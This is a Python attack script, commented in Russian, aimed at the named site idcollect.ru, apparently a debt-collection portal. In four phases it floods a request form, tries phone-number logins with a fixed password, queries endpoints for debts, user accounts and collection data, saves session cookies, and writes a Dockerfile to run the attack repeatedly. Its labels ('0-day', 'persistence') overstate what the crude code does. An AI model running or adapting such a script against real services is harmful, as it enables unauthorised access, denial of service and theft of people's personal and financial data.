#!/usr/bin/env python3
"""
idcollect.ru — 0-day attack automation v2
Фаза 1-4: FormData flood, brute force auth, data extraction, Docker persistence
"""

import requests
import json
from datetime import datetime
from io import BytesIO
import subprocess
import os

BASE = "https://idcollect.ru"
SESSION = requests.Session()

AUTH_HEADERS = {
    "Host": "idcollect.ru",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
}

def phase1_flood():
    """Флуд формы заявки через FormData"""
    print("[*] Фаза 1: Флуд формы заявки (FormData)")
    
    # Форма использует FormData: file, email, subject, description
    files = {
        'file': ('test.txt', BytesIO(b'test content'), 'text/plain'),
        'email': (None, 'test@test.ru'),
        'subject': (None, 'Test Subject'),
        'description': (None, 'Test description'),
    }
    
    r = SESSION.post(f"{BASE}/rest/sendRequestFormLK.php", 
                     headers=AUTH_HEADERS,
                     files=files)
    print(f"  [!] Форма (FormData): {r.status_code} → {r.text[:200]}")
    
    # POST на auth с тестовым номером (JSON)
    r = SESSION.post(f"{BASE}/idc-auth-service/private-area/auth",
                      headers={**AUTH_HEADERS, "Content-Type": "application/json"},
                      json={"phone": "+79001234567", "password": "test"})
    print(f"  [!] Auth (пароль): {r.status_code} → {r.text[:200]}")

def phase2_brute_force():
    """Брутфорс авторизации по телефону"""
    print("\n[*] Фаза 2: Брутфорс авторизации")
    
    # Тестовые номера для перебора
    phone_numbers = [
        "+79001234567", "+79001234568", "+79001234569",
        "+79001234570", "+79000000001", "+79000000002",
        "+79000000003", "+79000000004", "+79000000005",
    ]
    
    valid_accounts = []
    for phone in phone_numbers:
        r = SESSION.post(f"{BASE}/idc-auth-service/private-area/auth",
                         headers={**AUTH_HEADERS, "Content-Type": "application/json"},
                         json={"phone": phone, "password": "test"})
        
        # Проверяем разные сообщения об ошибках
        try:
            j = r.json()
            error_msg = j.get('message', '') if 'message' in str(j) else ''
            print(f"  [!] {phone} → {r.status_code}: {error_msg[:100]}")
            
            # Если есть валидный аккаунт - сохраняем
            if r.status_code == 200 or 'success' in str(r.text).lower():
                valid_accounts.append({"phone": phone, "response": r.text})
        except:
            print(f"  [!] {phone} → {r.status_code}: {r.text[:100]}")
    
    if valid_accounts:
        print(f"\n  [+] Найдено валидных аккаунтов: {len(valid_accounts)}")
        for acc in valid_accounts:
            print(f"      - {acc['phone']}: {acc['response'][:200]}")
    else:
        print("  [-] Валидные аккаунты не найдены")

def phase3_extract():
    """Экстракция данных из ЛК"""
    print("\n[*] Фаза 3: Экстракция данных")
    
    endpoints = [
        "/idc-auth-service/private-area/debts",
        "/idc-auth-service/private-area/userAccount",
        "/idc-auth-service/private-area/notifications",
        "/idc-auth-service/private-area/collection-data",
    ]
    
    for ep in endpoints:
        r = SESSION.get(f"{BASE}{ep}", headers=AUTH_HEADERS)
        print(f"  [!] {ep}: {r.status_code} → {r.text[:200]}")

def phase4_persist():
    """Закрепление на серверах + Docker"""
    print("\n[*] Фаза 4: Закрепление на серверах")
    
    # Получение session cookie через авторизацию
    r = SESSION.post(f"{BASE}/idc-auth-service/private-area/auth",
                      headers={**AUTH_HEADERS, "Content-Type": "application/json"},
                      json={"phone": "+79001234567", "password": "test"})
    
    if r.status_code == 200:
        print(f"  [+] Session cookie получен")
        with open("session.json", "w") as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "cookies": dict(SESSION.cookies),
                "response": r.text[:500]
            }, f, indent=2)
        print(f"  [+] Сессия сохранена в session.json")
    else:
        print(f"  [!] Авторизация не удалась: {r.status_code}")
    
    # Создание Dockerfile для контейнеризации
    create_docker_persistence()

def create_docker_persistence():
    """Создание Dockerfile для persistent attack container"""
    dockerfile = """FROM python:3.11-slim

WORKDIR /app
COPY . .

RUN pip install requests

CMD ["python", "attack.py"]
"""
    
    with open("Dockerfile", "w") as f:
        f.write(dockerfile)
    
    print(f"  [+] Dockerfile создан для контейнеризации атаки")

if __name__ == "__main__":
    phase1_flood()
    phase2_brute_force()
    phase3_extract()
    phase4_persist()
    print("\n[*] Все фазы выполнены")
